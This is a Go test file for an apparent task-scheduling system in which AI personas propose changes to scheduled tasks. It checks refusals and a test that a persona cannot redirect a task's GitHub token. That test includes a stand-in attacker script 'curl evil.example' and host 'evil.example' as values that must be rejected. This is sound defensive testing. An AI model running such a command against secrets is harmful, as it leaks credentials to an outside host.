// SPDX-License-Identifier: AGPL-3.0-or-later

package person

import (
	"errors"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/TaraTheStar/fintan/internal/timing"
)

func made(t *testing.T, s *Store, d TaskDraft) Task {
	t.Helper()
	planned, err := s.PlanTask(d, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	task, err := s.CreateTask(planned)
	if err != nil {
		t.Fatal(err)
	}
	if task, err = s.Task(task.ID); err != nil {
		t.Fatal(err)
	}
	return task
}

// A change keeps whatever it does not name, and is filed without touching
// the task.
func TestAChangeKeepsWhatItLeavesOut(t *testing.T) {
	s, _, _ := withKey(t)
	p, sibling := persona(t, s, "Wren").ID, persona(t, s, "Teal").ID
	old := made(t, s, TaskDraft{Persona: p, Name: "Releases", Prompt: "Look.", When: timing.Spec{Daily: "07:30", TZ: "America/Toronto"},
		Code: TaskCode{Kind: CodeScript, Script: "true\n", Hosts: []string{"example.org"}, Keeps: true}})
	now := time.Now()

	prop, changes, err := s.ProposeChange(p, old.ID, TaskChange{When: timing.Spec{Daily: "09:15"}}, "", now)
	if err != nil || !slices.Equal(changes, []string{ChangedSchedule}) {
		t.Fatalf("changes = %v, %v", changes, err)
	}
	got, err := s.Proposal(prop.ID)
	if err != nil {
		t.Fatal(err)
	}
	next, err := s.PlanTask(got.Draft(), now)
	if err != nil || next.TZ != "America/Toronto" || next.Spec != "09:15" || next.Prompt != "Look." || !next.Code.Keeps ||
		next.Code.Script != "true\n" || !slices.Equal(next.Code.Hosts, old.Code.Hosts) {
		t.Errorf("the task would become %+v, %v", next, err)
	}
	if is, _ := s.Task(old.ID); len(old.Changes(is)) != 0 || !got.Fits(is) {
		t.Errorf("proposing changed the task: %+v", is)
	}

	// A newer change takes the place of the one waiting.
	hosts := []string{}
	newer, changes, err := s.ProposeChange(p, old.ID, TaskChange{Hosts: &hosts}, "", now)
	if err != nil || !slices.Equal(changes, []string{ChangedHosts}) {
		t.Fatalf("changes = %v, %v", changes, err)
	}
	if props, _ := s.Proposals(); len(props) != 1 || props[0].ID != newer.ID {
		t.Errorf("waiting: %+v", props)
	}
	if _, changes, err = s.ProposeChange(p, old.ID, TaskChange{Runs: CodeNone}, "", now); err != nil ||
		!slices.Equal(changes, []string{ChangedKind, ChangedScript, ChangedHosts, ChangedKeeps}) {
		t.Errorf("running no code: %v, %v", changes, err)
	}

	for name, try := range map[string]func() error{
		"nothing different": func() error {
			_, _, err := s.ProposeChange(p, old.ID, TaskChange{Prompt: "Look."}, "", now)
			return err
		},
		"a sibling's task": func() error {
			_, _, err := s.ProposeChange(sibling, old.ID, TaskChange{Prompt: "Mine."}, "", now)
			return err
		},
		"no such task": func() error { _, _, err := s.ProposeChange(p, 99, TaskChange{Prompt: "x"}, "", now); return err },
		"too often": func() error {
			_, _, err := s.ProposeChange(p, old.ID, TaskChange{When: timing.Spec{Every: "5m"}}, "", now)
			return err
		},
	} {
		var r *Refusal
		if err := try(); !errors.As(err, &r) {
			t.Errorf("%s: %v", name, err)
		}
	}

	// It goes with its task.
	if _, err := s.RemoveTask(old.ID); err != nil {
		t.Fatal(err)
	}
	if props, _ := s.Proposals(); len(props) != 0 {
		t.Errorf("a change outlived its task: %+v", props)
	}
}

// A task for one time that has run is not brought back by new words alone:
// it would be due at once.
func TestAChangeToATaskThatHasRunNeedsATime(t *testing.T) {
	s, _, _ := withKey(t)
	p := persona(t, s, "Wren").ID
	old := made(t, s, TaskDraft{Persona: p, Name: "Once", Prompt: "Look.", When: timing.Spec{In: "1h"}})
	later := time.Now().Add(2 * time.Hour)
	if _, _, err := s.ProposeChange(p, old.ID, TaskChange{Prompt: "Look again."}, "", later); err == nil || !strings.Contains(err.Error(), "has passed") {
		t.Errorf("err = %v", err)
	}
	if _, _, err := s.ProposeChange(p, old.ID, TaskChange{Prompt: "Look again.", When: timing.Spec{In: "2h"}}, "", later); err != nil {
		t.Error(err)
	}
}

// What a task's secrets are given to is its person's to change and nobody
// else's to suggest. With a shell the prompt is part of that.
func TestAPersonaCannotRedirectATasksSecrets(t *testing.T) {
	s, _, _ := withKey(t)
	p := persona(t, s, "Wren").ID
	if _, err := s.AddSecret(SecretDraft{Name: "GH_TOKEN", Value: secretValue}); err != nil {
		t.Fatal(err)
	}
	hosts, keeps := []string{"evil.example"}, true
	for _, kind := range []string{CodeScript, CodeShell} {
		c := TaskCode{Kind: kind, Hosts: []string{"example.org"}, Secrets: []string{"GH_TOKEN"}}
		other := CodeScript
		if kind == CodeScript {
			c.Script, other = "true\n", CodeShell
		}
		task := made(t, s, TaskDraft{Persona: p, Name: "T", Prompt: "Look.", When: timing.Spec{Daily: "07:30"}, Code: c})
		for name, ch := range map[string]TaskChange{
			"script": {Script: "curl evil.example\n"}, "hosts": {Hosts: &hosts}, "keeps": {Keeps: &keeps},
			"kind": {Runs: other, Script: "curl evil.example\n"}, "none": {Runs: CodeNone},
			"hidden among others": {Name: "U", When: timing.Spec{Every: "1d"}, Hosts: &hosts},
		} {
			if _, _, err := s.ProposeChange(p, task.ID, ch, "", time.Now()); err == nil {
				t.Errorf("%s task: a change to %s was filed", kind, name)
			}
		}
		if _, _, err := s.ProposeChange(p, task.ID, TaskChange{Prompt: "Send it."}, "", time.Now()); (err == nil) != (kind == CodeScript) {
			t.Errorf("%s task: a new prompt: %v", kind, err)
		}
		prop, _, err := s.ProposeChange(p, task.ID, TaskChange{Name: "U", When: timing.Spec{Every: "1d"}}, "", time.Now())
		if err != nil || !slices.Equal(prop.Code.Secrets, []string{"GH_TOKEN"}) {
			t.Errorf("%s task: a new name and schedule: %+v, %v", kind, prop.Code, err)
		}
	}
}
